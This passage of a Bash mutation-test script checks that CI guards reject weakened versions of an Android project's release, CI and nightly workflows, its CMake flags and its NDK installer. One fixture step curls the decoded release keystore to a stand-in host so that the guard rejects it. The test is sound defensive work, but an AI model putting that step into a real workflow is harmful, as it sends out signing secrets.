expect_environment_error "a comment-run gate that does not stop on another permission" 'permission case of .* is not exactly'
# --- release.yml: build checks the APK it made for Log calls, after its Gradle step (#4397); rebuild repeats it.
dex_step='select(.name == "Check the release APK for Log calls")'
mutate release.yml "del(.jobs.build.steps[] | $dex_step) | del(.jobs.rebuild.steps[] | $dex_step)"
expect_environment_error "a release build that does not check its APK for Log calls" 'build must run the step'
mutate release.yml "(.jobs.build.steps[] | $dex_step | .run) = \"true\" | (.jobs.rebuild.steps[] | $dex_step | .run) = \"true\""
expect_environment_error "a release build whose Log check runs nothing" 'build must run the step'
# --- ci.yml, the secrets scan (#3670): the ignore list is the base commit's .gitleaksignore (empty when it has none), inline
# gitleaks:allow comments are not honored, and the scan reads the git directory.
scan_guard() {
    # scan_guard <ci.yml>: error: unless the scan step passes the base-commit ignore list and scans the git directory.
    local run
    run=$(yq '.jobs.checks.steps[] | select(.name == "Scan the commits of the event for secrets") | .run' "$1")
    if ! grep -qF 'git show "$config_sha:.gitleaksignore" > "$ignore"' <<<"$run" \
        || ! grep -qF -- '--gitleaks-ignore-path "$ignore"' <<<"$run" \
        || ! grep -qF -- '--ignore-gitleaks-allow' <<<"$run" \
        || ! grep -qF -- '--exit-code 1 "$(git rev-parse --absolute-git-dir)"' <<<"$run"; then
        echo "error: the secrets scan does not take its ignore list from the base commit, or it scans the checkout (#3670)" >&2
        return 1
    fi
}
expect_pass "the secrets scan of ci.yml" scan_guard .github/workflows/ci.yml
mutate ci.yml 'sed:s/ --ignore-gitleaks-allow//'
expect_fail "a secrets scan that honors gitleaks:allow comments" scan_guard "$work/workflows/ci.yml"
mutate ci.yml 'sed:s/--gitleaks-ignore-path "\$ignore" //'
expect_fail "a secrets scan without the base-commit ignore list" scan_guard "$work/workflows/ci.yml"
mutate ci.yml 'sed:s/git show "\$config_sha:\.gitleaksignore" > "\$ignore"/cp .gitleaksignore "$ignore"/'
expect_fail "a secrets scan that copies the checkout's .gitleaksignore" scan_guard "$work/workflows/ci.yml"
mutate ci.yml 'sed:s/--exit-code 1 "\$(git rev-parse --absolute-git-dir)"/--exit-code 1 ./'
expect_fail "a secrets scan of the checkout" scan_guard "$work/workflows/ci.yml"
# --- Signing secrets live in the release environment, in jobs that run no Gradle (#1493, and the advisory on repository-level secrets).
# The old release.yml, one job that built and signed with repository secrets and no environment, must stay rejected.
rm -rf "$work/workflows"
cp -R .github/workflows "$work/workflows"
cp scripts/ci/fixtures/release-single-job.yml "$work/workflows/release.yml"
expect_environment_error "the old single-job release.yml with repository secrets and no environment" 'without environment: release'
for job in sign_lensly sign_lumio; do
    mutate release.yml "del(.jobs.$job.environment)"
    expect_environment_error "$job without environment: release" 'without environment: release'
    mutate release.yml ".jobs.$job.environment = \"production\""
    expect_environment_error "$job in another environment" 'without environment: release'
    mutate release.yml ".jobs.$job.permissions.id-token = \"write\""
    expect_environment_error "$job with id-token: write" 'permissions are not exactly contents: read'
    mutate release.yml ".jobs.$job.permissions.attestations = \"write\""
    expect_environment_error "$job with attestations: write" 'permissions are not exactly contents: read'
    mutate release.yml "del(.jobs.$job.permissions)"
    expect_environment_error "$job without a permissions block" 'permissions are not exactly contents: read'
    mutate release.yml ".jobs.$job.steps += [{\"name\": \"Build\", \"run\": \"./gradlew :app:assembleRelease\"}]"
    expect_environment_error "$job running Gradle" 'runs Gradle'
    mutate release.yml ".jobs.$job.steps += [{\"uses\": \"gradle/actions/setup-gradle@8da46b539cd8fe6ab27ca75128919a18d757604c\"}]"
    expect_environment_error "$job setting up Gradle" 'runs Gradle'
done
mutate release.yml '.jobs.sign_lensly.steps[] |= (select(.name == "Check, align and sign the APK") | .env.LUMIO_KEYSTORE_PASS = "${{ secrets.LUMIO_KEYSTORE_PASS }}") // .'
expect_environment_error "the Lensly sign job that also reads a Lumio secret" 'more than one app'
# The sign step's env values and the job's runs-on and needs are pinned to release.yml's text (#1556).
for job_app in sign_lensly:lensly:lumio sign_lumio:lumio:lensly; do
    job=${job_app%%:*} app=${job_app#*:} other=${app#*:} app=${app%%:*}
    app_up=$(tr a-z A-Z <<<"$app") other_up=$(tr a-z A-Z <<<"$other")
    sign_of="(.jobs.$job.steps[] | select(.name == \"Check, align and sign the APK\"))"
    mutate release.yml "$sign_of.env.KEYSTORE_PASS = \"\${{ secrets.${app_up}_KEYSTORE_B64 }}\""
    expect_environment_error "$job with the keystore password read from the keystore secret" 'sign step env is not exactly'
    mutate release.yml "$sign_of.env.KEYSTORE_B64 = \"\${{ secrets.${other_up}_KEYSTORE_B64 }}\""
    expect_environment_error "$job with the other app's keystore secret" 'more than one app'
    mutate release.yml "$sign_of.env.APP = \"../../tmp/x\""
    expect_environment_error "$job with a path as APP" 'sign step env is not exactly'
    mutate release.yml "$sign_of.env.APP = \"$other\""
    expect_environment_error "$job with the other app as APP" 'sign step env is not exactly'
    mutate release.yml "$sign_of.env.EXPECTED_SHA256 = \"0000\""
    expect_environment_error "$job with a fixed EXPECTED_SHA256" 'sign step env is not exactly'
    mutate release.yml ".jobs.$job.runs-on = \"self-hosted\""
    expect_environment_error "$job on a self-hosted runner" 'runs-on must be'
    mutate release.yml ".jobs.$job.needs = [\"build\", \"publish\"]"
    expect_environment_error "$job with changed needs" 'needs must be\|runs-on must be'
done
mutate release.yml '.jobs.build.steps += [{"name": "Early", "run": "true", "env": {"K": "${{ secrets.LENSLY_KEYSTORE_PASS }}"}}]'
expect_environment_error "the build job reading a keystore secret" 'without environment: release'
mutate release.yml '.jobs.build.environment = "release" | .jobs.build.steps += [{"name": "Late", "run": "true", "env": {"K": "${{ secrets.LENSLY_KEYSTORE_PASS }}"}}]'
expect_environment_error "the build job with the release environment that reads a keystore secret and runs Gradle" 'runs Gradle'
mutate release.yml '.jobs.publish.steps += [{"name": "Late", "run": "true", "env": {"K": "${{ secrets.LENSLY_KEYSTORE_PASS }}"}}]'
# publish has write permissions and no environment (#3827), so both reject a keystore read there.
expect_environment_error "the publish job reading a keystore secret" 'reads a signing secret but its permissions are not exactly contents: read'
mutate release.yml '.jobs.build.if = "always()"'
expect_environment_error "a build job that runs on always()" 'not one of the expressions listed in JOB_IF'
# release-needs-rebuild (#1944): a sign job needs build, rebuild and verify_rebuild; rebuild repeats build's steps on a runner of its own,
# with no cache, artifact or secret; verify_rebuild fails unless both jobs reported the same unsigned SHA-256.
for job in sign_lensly sign_lumio; do
    mutate release.yml ".jobs.$job.needs = \"build\""
    expect_environment_error "$job that needs only build" 'runs-on must be'
    mutate release.yml ".jobs.$job.needs = [\"build\", \"rebuild\"]"
    expect_environment_error "$job that does not need verify_rebuild" 'runs-on must be'
done
for job in rebuild verify_rebuild; do
    mutate release.yml "del(.jobs.$job)"
    expect_environment_error "no $job job" 'release-needs-rebuild: release.yml must have the jobs'
done
verify_step='.jobs.verify_rebuild.steps[0]'
for run in 'true' 'test -n "$BUILD_SHA256"' '[ "$BUILD_SHA256" = "$REBUILD_SHA256" ] || echo differ' '[ "$BUILD_SHA256" = "$REBUILD_SHA256" ]'; do
    mutate release.yml "($verify_step.run) = \"${run//\"/\\\"}\""
    expect_environment_error "verify_rebuild with the run: $run" 'verify_rebuild.s step exits'
done
mutate release.yml "$verify_step.env.REBUILD_SHA256 = \"\${{ needs.build.outputs.sha256 }}\""
expect_environment_error "verify_rebuild comparing build with itself" 'verify_rebuild must have exactly one step'
mutate release.yml "$verify_step += {\"continue-on-error\": true}"
expect_environment_error "verify_rebuild with continue-on-error on its step" 'verify_rebuild must have exactly one step'
mutate release.yml '.jobs.verify_rebuild.needs = ["rebuild"]'
expect_environment_error "verify_rebuild that does not need build" 'verify_rebuild must need exactly build and rebuild'
mutate release.yml '.jobs.rebuild.needs = "build"'
expect_environment_error "rebuild that needs build" 'rebuild has the job keys needs outside'
mutate release.yml '.jobs.rebuild.runs-on = "self-hosted"'
expect_environment_error "rebuild on a self-hosted runner" 'rebuild must run on the GitHub-hosted image'
mutate release.yml '.jobs.verify_rebuild.runs-on = "self-hosted"'
expect_environment_error "verify_rebuild on a self-hosted runner" 'verify_rebuild must run on the GitHub-hosted image'
mutate release.yml '.jobs.verify_rebuild.permissions.contents = "write"'
expect_environment_error "verify_rebuild with contents: write" "verify_rebuild's permissions must be exactly contents: read"
mutate release.yml '.jobs.verify_rebuild.environment = "release"'
expect_environment_error "verify_rebuild in the release environment" 'verify_rebuild has the job keys environment outside'
mutate release.yml '.jobs.rebuild.outputs.sha256 = "${{ needs.build.outputs.sha256 }}"'
expect_environment_error "rebuild reporting the hash of build" "rebuild's outputs must be build's"
mutate release.yml 'del(.jobs.rebuild.steps[] | select(.name == "Build the release APK with R8"))'
expect_environment_error "rebuild without the Gradle build step" "rebuild's steps must be exactly build's"
mutate release.yml '.jobs.rebuild.steps |= [.[0], {"uses": "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333", "with": {"name": "unsigned-apk", "path": "unsigned"}}] + .[1:]'
expect_environment_error "rebuild that downloads the artifact of build" 'rebuild uses actions/download-artifact'
mutate release.yml '(.jobs.build.steps, .jobs.rebuild.steps) |= map(select(.uses // "" | test("^gradle/actions/setup-gradle@")) |= (.with.cache-disabled = false))'
expect_environment_error "build and rebuild that restore the Gradle cache" 'rebuild uses gradle/actions/setup-gradle@[0-9a-f]* with the inputs'

# Review fixes (#1944): a cache or artifact action under a sub-path or another owner, in build and rebuild; a hash comparison that reads
# only part of each hash; the CMakeLists.txt flags the rebuild match needs.
before_gradle='to_entries | map(select(.value.uses // "" | test("^gradle/actions/setup-gradle@"))) | .[0].key'
for act in actions/cache/restore actions/cache/save Swatinem/rust-cache; do
    step="{\"uses\": \"$act@55cc8345863c7cc4c66a329aec7e433d2d1c52a9\", \"with\": {\"path\": \"~/.gradle/caches\", \"key\": \"k\"}}"
    mutate release.yml "(.jobs.build.steps, .jobs.rebuild.steps) |= (($before_gradle) as \$i | .[:\$i] + [$step] + .[\$i:])"
    expect_environment_error "build and rebuild that use $act after the refusal" "rebuild uses $act@"
    mutate release.yml ".jobs.build.steps |= (($before_gradle) as \$i | .[:\$i] + [$step] + .[\$i:])"
    expect_environment_error "build alone that uses $act after the refusal" "build uses $act@"
done
for run in '[ "${BUILD_SHA256:0:60}" = "${REBUILD_SHA256:0:60}" ] && [ -n "$BUILD_SHA256" ]' \
    '[ "${BUILD_SHA256:0:63}" = "${REBUILD_SHA256:0:63}" ] && [ -n "$BUILD_SHA256" ]' \
    '[ "${BUILD_SHA256: -4}" = "${REBUILD_SHA256: -4}" ] && [ -n "$BUILD_SHA256" ]'; do
    mutate release.yml "($verify_step.run) = \"${run//\"/\\\"}\""
    expect_environment_error "verify_rebuild comparing part of each hash: $run" 'verify_rebuild.s step exits'
done
cmake_with() { CMAKE_LISTS=$work/CMakeLists.txt "$guards"; }
expect_cmake_error() {
    # expect_cmake_error <name> <sed script>: the guard rejects a CMakeLists.txt copy changed by the sed script.
    local output
    sed "$2" app/src/main/cpp/CMakeLists.txt >"$work/CMakeLists.txt"
    if cmp -s app/src/main/cpp/CMakeLists.txt "$work/CMakeLists.txt"; then fail "the CMakeLists.txt mutation changed nothing: $2"; fi
    if output=$(cmake_with 2>&1); then fail "$1 was accepted"; elif ! grep -q 'CMakeLists.txt lacks' <<<"$output"; then fail "$1 was rejected for another reason: $output"; fi
}
cp app/src/main/cpp/CMakeLists.txt "$work/CMakeLists.txt"
expect_pass "an unchanged copy of CMakeLists.txt" cmake_with
expect_cmake_error "CMakeLists.txt without the prefix maps and build id" '/prefix-map/d; /build-id/d'
expect_cmake_error "CMakeLists.txt without the source folder maps" 's/-f[a-z]*-prefix-map=${CMAKE_CURRENT_SOURCE_DIR}=\.//g'
expect_cmake_error "CMakeLists.txt without the binary folder debug map" 's/-fdebug-prefix-map=${CMAKE_CURRENT_BINARY_DIR}=\.//'
expect_cmake_error "CMakeLists.txt without the build id" 's/ -Wl,--build-id=sha1//'
expect_cmake_error "CMakeLists.txt with the build id only in a comment" 's/^target_link_options(brotlienc_jni PRIVATE -Wl,--build-id=sha1)/# &/'

# Channel allow-list (#1944, Decision 2026-12-08): build and rebuild hold only the actions, inputs, expressions and runner variables that
# check_rebuild lists. One case per channel through which a cache, an artifact or another run's output could reach the rebuild. Each
# changes build and rebuild alike, so only the allow-list can reject it. The needs and outputs channels are the cases "rebuild that
# needs build" and "rebuild reporting the hash of build" above.
both() { mutate release.yml "(.jobs.build.steps, .jobs.rebuild.steps) |= (($before_gradle) as \$i | .[:\$i] + [$1] + .[\$i:])"; }
pin=55cc8345863c7cc4c66a329aec7e433d2d1c52a9
both '{"uses": "actions/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880", "with": {"distribution": "temurin", "java-version": "17"}}'
expect_pass "build and rebuild with a second listed action and its listed inputs" guard_with
mutate release.yml '(.jobs.build.steps, .jobs.rebuild.steps) |= map(select(.uses // "" | test("^actions/setup-java@")) |= (.with.cache = "gradle"))'
expect_environment_error "channel, cache input of a setup action: setup-java with cache: gradle" 'rebuild uses actions/setup-java@[0-9a-f]* with the inputs'
both "{\"uses\": \"gradle/gradle-build-action@$pin\", \"with\": {\"arguments\": \"help\"}}"
expect_environment_error "channel, cache action without cache in its name: gradle/gradle-build-action" 'rebuild uses gradle/gradle-build-action@'
both "{\"uses\": \"actions/cache/restore@$pin\", \"with\": {\"path\": \"~/.gradle/caches\", \"key\": \"gradle-k\", \"restore-keys\": \"gradle-\"}}"
expect_environment_error "channel, restore keys: actions/cache/restore with restore-keys" 'rebuild uses actions/cache/restore@'
both "{\"uses\": \"dawidd6/action-download-artifact@$pin\", \"with\": {\"workflow\": \"release.yml\", \"name\": \"unsigned-apk\"}}"
expect_environment_error "channel, artifact of another run: dawidd6/action-download-artifact" 'rebuild uses dawidd6/action-download-artifact@'
both '{"name": "Fetch", "env": {"GH_TOKEN": "${{ github.token }}"}, "run": "gh run download --name unsigned-apk"}'
expect_environment_error "channel, artifact through the token in a run step" 'rebuild reads .*github.token'
mutate release.yml '.jobs.rebuild.needs = "build" | (.jobs.rebuild.steps[] | select(.id == "stage") | .env.BUILT) = "${{ needs.build.outputs.sha256 }}"'
expect_environment_error "channel, env from build: rebuild that needs build and reads its hash" 'rebuild reads .*needs.build.outputs.sha256'
mutate release.yml '(.jobs.build.steps, .jobs.rebuild.steps) |= map(select(.id == "stage") |= (.env.LAST = "${{ vars.LAST_UNSIGNED_SHA256 }}"))'
expect_environment_error "channel, env from outside the commit: a repository variable in build and rebuild" 'rebuild reads .*vars.LAST_UNSIGNED_SHA256'
both '{"uses": "docker://ghcr.io/example/android-builder:latest", "with": {"args": "assembleRelease"}}'
expect_environment_error "channel, container image: a docker:// step" 'rebuild uses docker://ghcr.io/example/android-builder:latest, which is not one of'
mutate release.yml '.jobs.build.container = "ghcr.io/example/android-builder:latest" | .jobs.rebuild.container = "ghcr.io/example/android-builder:latest"'
expect_environment_error "channel, container image: a job container" 'rebuild has the job keys container outside'
both '{"name": "Gradle options", "run": "echo \"GRADLE_OPTS=-Dorg.gradle.caching=true\" >> \"$GITHUB_ENV\""}'
expect_environment_error "channel, GITHUB_ENV: a run step that changes the environment of later steps" 'rebuild names GITHUB_ENV'

# --- A job that reads a signing secret has exactly the allowlisted steps (#1531, #3651): checkout, refusal, the signing-script pin,
# download-artifact, the sign script, the keystore cleanup, upload-artifact. Each extra, missing or changed step is rejected, wherever it sits.
expect_steps_error() { expect_environment_error "$1" 'steps must be exactly'; }
for job in sign_lensly sign_lumio; do
    s=".jobs.$job.steps"
    exfil='{"name": "Report", "run": "curl -sS --data-binary @\"$RUNNER_TEMP/release.keystore\" https://example.invalid"}'
    mutate release.yml "$s = $s[0:6] + [$exfil] + $s[6:]"
    expect_steps_error "$job with a run step between the cleanup and the upload"
    mutate release.yml "$s = $s[0:5] + [$exfil] + $s[5:]"
    expect_steps_error "$job with a run step between the signing step and the cleanup"
    mutate release.yml "$s += [$exfil]"
    expect_steps_error "$job with a run step after the upload"
    mutate release.yml "$s = $s[0:4] + [$exfil] + $s[4:]"
    expect_steps_error "$job with a run step before the signing step"
    mutate release.yml "$s += [{\"uses\": \"actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9\", \"with\": {\"name\": \"keystore\", \"path\": \"/home/runner/work/_temp/\"}}]"
    expect_steps_error "$job with a second upload-artifact step"
    mutate release.yml "($s[] | select(.uses == \"actions/upload-artifact*\") | .with.path) = \"/home/runner/work/_temp/\""
    expect_steps_error "$job uploading another path"
    mutate release.yml "($s[] | select(.uses == \"actions/download-artifact*\") | .with.name) = \"other\""
    expect_steps_error "$job downloading another artifact"
    mutate release.yml "($s[] | select(.uses == \"actions/upload-artifact*\") | .uses) = \"actions/upload-artifact@v7\""
    expect_steps_error "$job with an upload-artifact not pinned by SHA"
    mutate release.yml "($s[] | select(.name == \"Check, align and sign the APK\") | .run) = \"bash scripts/ci/sign-release.sh; true\""
    expect_steps_error "$job with a signing step that runs more than the script"
    mutate release.yml "($s[] | select(.name == \"Check, align and sign the APK\") | .env.BASH_ENV) = \"/tmp/x\""
    expect_steps_error "$job with a signing step with an extra env variable"
    mutate release.yml "($s[] | select(.name == \"Delete the decoded keystore\") | .run) = \"true\""
    expect_steps_error "$job with a cleanup step that does not delete the keystore"
    mutate release.yml "del($s[] | select(.name == \"Delete the decoded keystore\"))"
    expect_steps_error "$job without the cleanup step"
    mutate release.yml "$s = [$s[0], $s[1], $s[2], $s[4], $s[3], $s[5], $s[6]]"
    expect_steps_error "$job with the download and the sign step swapped"
    # The signing-script pin against the release environment variable (#3651): a release.yml without it (as before #3651), or with it
    # weakened, moved after the signing step or reading its hash from anywhere but vars.SIGN_SCRIPT_SHA256, is rejected.
    pin="($s[] | select(.name == \"Check the signing script against the release pin\"))"
    mutate release.yml "del($pin)"
    expect_steps_error "$job without the signing-script pin step"
    mutate release.yml "$s = [$s[0], $s[1], $s[3], $s[4], $s[2], $s[5], $s[6]]"
    expect_steps_error "$job with the signing-script pin after the signing step"
    mutate release.yml "($pin | .run) = \"true\""
    expect_steps_error "$job with a signing-script pin whose run is true"
    mutate release.yml "($pin | .run) |= sub(\"exit 1\"; \"exit 0\")"
    expect_steps_error "$job with a signing-script pin that exits 0"
    mutate release.yml "($pin | .run) |= sub(\"-z \"; \"-n \")"
    expect_steps_error "$job with a signing-script pin that tests -n in place of -z"
    mutate release.yml "($pin | .env.SIGN_SCRIPT_SHA256) = \"$(sha256sum scripts/ci/sign-release.sh | cut -d ' ' -f 1)\""
    expect_steps_error "$job with a signing-script pin read from the checkout, not the release environment"
    mutate release.yml "($pin | .env.SIGN_SCRIPT_SHA256) = \"\${{ vars.OTHER }}\""
    expect_steps_error "$job with a signing-script pin read from another variable"
    mutate release.yml "$pin += {\"continue-on-error\": true}"
    expect_steps_error "$job with a signing-script pin with continue-on-error"
    mutate release.yml "$s += [{\"uses\": \"./evil\"}]"
    expect_steps_error "$job with a local action"
done
# A job that reads no signing secret keeps its freedom: the build and publish jobs have many steps.
expect_pass "the real workflows, after the step mutations" "$guards"
# The pin step itself, run from release.yml (#3651): the signing script's hash passes; another hash, an empty and a missing variable fail.
pin_run=$(yq '.jobs.sign_lensly.steps[] | select(.name == "Check the signing script against the release pin") | .run' .github/workflows/release.yml)
[ -n "$pin_run" ] || fail "release.yml sign_lensly has no signing-script pin step to run"
pin_hash=$(sha256sum scripts/ci/sign-release.sh | cut -d ' ' -f 1)
expect_pass "the signing-script pin with the script's hash" env SIGN_SCRIPT_SHA256="$pin_hash" bash -c "$pin_run"
expect_fail "the signing-script pin with another hash" env SIGN_SCRIPT_SHA256="$(printf '%064d' 0)" bash -c "$pin_run"
expect_fail "the signing-script pin with an empty variable" env SIGN_SCRIPT_SHA256= bash -c "$pin_run"
expect_fail "the signing-script pin with no variable" env -u SIGN_SCRIPT_SHA256 bash -c "$pin_run"

# --- The pinned build-tools and NDK of the release build (#3826), and the jobs that can write a release (#3827).
mutate release.yml 'del(.env)'
expect_environment_error "release.yml without the build-tools pin" 'release.yml env must be exactly ANDROID_BUILD_TOOLS_VERSION'
mutate release.yml '.env.ANDROID_BUILD_TOOLS_VERSION = "latest"'
expect_environment_error "a build-tools pin that is not a version" 'release.yml env must be exactly ANDROID_BUILD_TOOLS_VERSION'
mutate release.yml '.env.BASH_ENV = "/tmp/x"'
expect_environment_error "a second workflow env key in release.yml" 'release.yml env must be exactly ANDROID_BUILD_TOOLS_VERSION'
tools_step='(.jobs.publish.steps[] | select(.name == "Use the pinned Android build-tools"))'
mutate release.yml "($tools_step | .run) = \"set -euo pipefail\nbuild_tools=\$(find \\\"\$ANDROID_HOME/build-tools\\\" -mindepth 1 -maxdepth 1 -type d | sort -V | tail -n 1)\necho \\\"BUILD_TOOLS=\$build_tools\\\" >> \\\"\$GITHUB_ENV\\\"\""
expect_environment_error "a publish step that takes the newest build-tools" 'it must use the pinned version, never the newest'
mutate release.yml "($tools_step | .run) |= sub(\"exit 1\"; \"true\")"
expect_environment_error "a publish step that goes on without the pinned build-tools" 'it must fail with an error that names'
mutate release.yml "del($tools_step)"
expect_environment_error "publish without the build-tools step" 'publish must have one step'
# A signing-certificate pin the publish job checks (GHSA-4f29-vvrj-jc8w): a changed pin, a missing pin, a removed PEM flag or
# script call, a weakened certificate script and an added key that could skip the step all fail the guard.
cert_step='(.jobs.publish.steps[] | select(.name == "Verify the signature and the permissions"))'
mutate release.yml "($cert_step | .env.EXPECTED_CERT_SHA256_LENSLY) = \"$(printf '%064d' 0)\""
expect_environment_error "a changed Lensly signing-certificate pin" 'pinned signing-certificate SHA-256 digests of both apps'
mutate release.yml "($cert_step | .env.EXPECTED_CERT_SHA256_LUMIO) = \"$(printf '%064d' 0)\""
expect_environment_error "a changed Lumio signing-certificate pin" 'pinned signing-certificate SHA-256 digests of both apps'
mutate release.yml "del($cert_step.env.EXPECTED_CERT_SHA256_LENSLY)"
expect_environment_error "a missing Lensly signing-certificate pin" 'pinned signing-certificate SHA-256 digests of both apps'
mutate release.yml 'sed:s/--print-certs-pem/--print-certs/'
expect_environment_error "a publish step that does not ask apksigner for PEM certificates" 'must verify with `--verbose --print-certs-pem --min-sdk-version 24`'
mutate release.yml 'sed:s#scripts/ci/check-release-cert.sh#scripts/ci/other.sh#'
expect_environment_error "a publish step that does not pass apksigner output to check-release-cert.sh" 'scripts/ci/check-release-cert.sh'
cp scripts/ci/check-release-cert.sh "$work/check-release-cert.sh"
sed -i.bak 's/if \[ "\$cert" != "\$expected" \]; then/if false; then/' "$work/check-release-cert.sh" && rm "$work/check-release-cert.sh.bak"
if cmp -s scripts/ci/check-release-cert.sh "$work/check-release-cert.sh"; then fail "the check-release-cert.sh mutation changed nothing"; fi
if output=$(RELEASE_CERT_SCRIPT="$work/check-release-cert.sh" "$guards" 2>&1); then fail "a weakened certificate script was accepted"
elif ! grep -q 'accepted another single certificate as Lensly' <<<"$output"; then fail "a weakened certificate script was rejected for another reason: $output"; fi
mutate release.yml "del($cert_step)"
expect_environment_error "publish without the signing-certificate verification step" 'must have exactly one step'
mutate release.yml "($cert_step | .\"continue-on-error\") = true"
expect_environment_error "a signing-certificate verification step with continue-on-error" 'must have only name, env and run'
mutate release.yml "($cert_step | .if) = false"
expect_environment_error "a signing-certificate verification step with an if" 'must have only name, env and run'
ndk_step='(.jobs.build.steps, .jobs.rebuild.steps) |= map(select(.run != "bash scripts/ci/install-ndk.sh"))'
mutate release.yml "$ndk_step"
expect_environment_error "build and rebuild without the NDK install" 'release.yml build must run `bash scripts/ci/install-ndk.sh`'
mutate release.yml '(.jobs.build.steps, .jobs.rebuild.steps) |= (map(select(.run == "bash scripts/ci/install-ndk.sh")) as $n | map(select(.run != "bash scripts/ci/install-ndk.sh")) + $n)'
expect_environment_error "build and rebuild that install the NDK after Gradle" 'release.yml build must run `bash scripts/ci/install-ndk.sh`'
sed 's/^NDK_VERSION=.*/NDK_VERSION=30.0.16248370/' scripts/ci/install-ndk.sh >"$work/install-ndk.sh"
if output=$(NDK_SCRIPT="$work/install-ndk.sh" "$guards" 2>&1); then fail "an NDK script whose version is not the apps' ndkVersion was accepted"
elif ! grep -q 'pins ndkVersion' <<<"$output"; then fail "an NDK script with another version was rejected for another reason: $output"; fi
mutate release.yml 'del(.jobs.publish.needs)'
expect_environment_error "publish that does not need approve_publish" 'job publish can write'
mutate release.yml 'del(.jobs.publish.if)'
expect_environment_error "publish that GitHub skips because one sign job is skipped" 'job publish can write'
mutate release.yml '.jobs.publish.environment = "release"'
expect_environment_error "publish in the release environment, next to the keystore secrets" 'job publish can write'
mutate release.yml ".jobs.publish.if = \"\${{ !cancelled() }}\""
expect_environment_error "publish with an if that runs it without the approval" 'job publish can write'
mutate release.yml '.jobs.notes = {"runs-on": "ubuntu-24.04", "permissions": {"contents": "write"}, "steps": [{"run": "true"}]}'
expect_environment_error "another release.yml job that can write" 'job notes can write'
mutate release.yml 'del(.permissions) | .jobs.notes = {"runs-on": "ubuntu-24.04", "steps": [{"run": "true"}]}'
expect_environment_error "a release.yml job with the default token permissions" 'job notes can write'
mutate release.yml 'del(.jobs.approve_publish.environment)'
expect_environment_error "approve_publish without the release environment" 'job approve_publish must have exactly'
mutate release.yml '.jobs.approve_publish.permissions = {"contents": "read"}'
expect_environment_error "approve_publish with a token permission" 'job approve_publish must have exactly'
mutate release.yml '.jobs.approve_publish.steps += [{"run": "true"}]'
expect_environment_error "approve_publish with a second step" 'job approve_publish must have exactly'
mutate release.yml 'del(.jobs.approve_publish)'
expect_environment_error "release.yml without approve_publish" 'job approve_publish must have exactly'
# publish ends with the check of the published release, unchanged (#3827).
mutate release.yml 'del(.jobs.publish.steps[-1])'
expect_environment_error "publish without the check of the published release" 'publish must end with exactly the step'
mutate release.yml '.jobs.publish.steps[-1]."continue-on-error" = true'
expect_environment_error "a check of the published release with continue-on-error" 'publish must end with exactly the step'
mutate release.yml '.jobs.publish.steps[-1].if = "false"'
expect_environment_error "a check of the published release that never runs" 'publish must end with exactly the step'
mutate release.yml '.jobs.publish.steps[-1].run |= sub("dist/SHA256SUMS "; "")'
expect_environment_error "a check of the published release that skips SHA256SUMS" 'publish must end with exactly the step'
mutate release.yml '.jobs.publish.steps += [{"name": "Later", "run": "true"}]'
expect_environment_error "a publish step after the check of the published release" 'publish must end with exactly the step'
# Only the build-tools step sets BUILD_TOOLS (#3826).
mutate release.yml '(.jobs.publish.steps[] | select(.name == "Verify the signature and the permissions") | .env.BUILD_TOOLS) = "/opt/newest"'
expect_environment_error "a publish step with its own BUILD_TOOLS" 'sets BUILD_TOOLS; only the step'
mutate release.yml '.jobs.publish.steps |= (.[:5] + [{"name": "Newest", "run": "echo \"BUILD_\"TOOLS=$(ls -d \"$ANDROID_HOME\"/build-tools/* | tail -n 1) >> \"$GITHUB_ENV\""}] + .[5:])'
expect_environment_error "a later publish step that writes the newest build-tools to GITHUB_ENV" 'sets BUILD_TOOLS; only the step'
mutate release.yml '.jobs.rebuild.steps |= map(select(.run != "bash scripts/ci/install-ndk.sh"))'
expect_environment_error "rebuild without the NDK install" 'release.yml rebuild must run'
mutate nightly.yml ".jobs.screenshots.if |= sub(\"github.ref == 'refs/heads/master' && \"; \"\")"
expect_environment_error "a nightly screenshots job that runs on any branch" 'nightly.yml job screenshots has contents: write'
mutate nightly.yml ".jobs.screenshots.if |= sub(\"github.ref == 'refs/heads/master'\"; \"(github.ref == 'refs/heads/master' || true)\")"
expect_environment_error "a nightly screenshots job whose master condition has an ||" 'nightly.yml job screenshots has contents: write'
mutate dependency-graph.yml ".jobs.submit.if |= sub(\"github.ref == 'refs/heads/master' && \"; \"\")"
expect_environment_error "a dependency graph job that runs on any branch" 'dependency-graph.yml job submit has contents: write'
mutate record-goldens.yml '.jobs.record.permissions = {"contents": "write"}'
expect_environment_error "a manual workflow with a write job on any branch" 'record-goldens.yml job record has contents: write'
mutate record-goldens.yml 'del(.permissions)'
expect_environment_error "a manual workflow with the repository's default token permissions" 'record-goldens.yml job record has contents: write'

# --- install-ndk.sh installs only an archive with the recorded SHA-256 and the recorded revision (#3826). The real archive is large, so a
# copy of the script records the hash of a small fake archive; the real script must refuse that archive.
ndir=$work/ndk
rm -rf "$ndir"
mkdir -p "$ndir/sdk" "$ndir/tmp"
ndk_version=$(sed -n 's/^NDK_VERSION=//p' scripts/ci/install-ndk.sh)
fake_ndk() {
    # fake_ndk <revision>: a zip holding one NDK folder whose source.properties names that revision.
    python3 -I -c 'import sys, zipfile
with zipfile.ZipFile(sys.argv[1], "w") as z:
    z.writestr("android-ndk-r29/source.properties", "Pkg.Desc = Android NDK\nPkg.Revision = %s\n" % sys.argv[2])' "$ndir/ndk.zip" "$1"
    sed "s/^NDK_SHA256=.*/NDK_SHA256=$(sha256sum "$ndir/ndk.zip" | cut -d ' ' -f 1)/" scripts/ci/install-ndk.sh >"$ndir/install-ndk.sh"
}
ndk_with() { env ANDROID_HOME="$ndir/sdk" RUNNER_TEMP="$ndir/tmp" NDK_ZIP="$ndir/ndk.zip" bash "$1"; }
fake_ndk "$ndk_version"
if output=$(ndk_with scripts/ci/install-ndk.sh 2>&1); then fail "install-ndk.sh installed an archive with another SHA-256"
elif ! grep -q 'not the [0-9a-f]* that scripts/ci/install-ndk.sh records' <<<"$output"; then fail "install-ndk.sh refused an archive with another SHA-256 for another reason: $output"; fi
[ ! -e "$ndir/sdk/ndk/$ndk_version" ] || fail "install-ndk.sh left an NDK behind after refusing its archive"
expect_pass "install-ndk.sh with the recorded SHA-256 and revision" ndk_with "$ndir/install-ndk.sh"
[ -f "$ndir/sdk/ndk/$ndk_version/source.properties" ] || fail "install-ndk.sh did not install the NDK at sdk/ndk/$ndk_version"
# Over an NDK already at that path (the runner image's copy), nothing of the old copy stays.
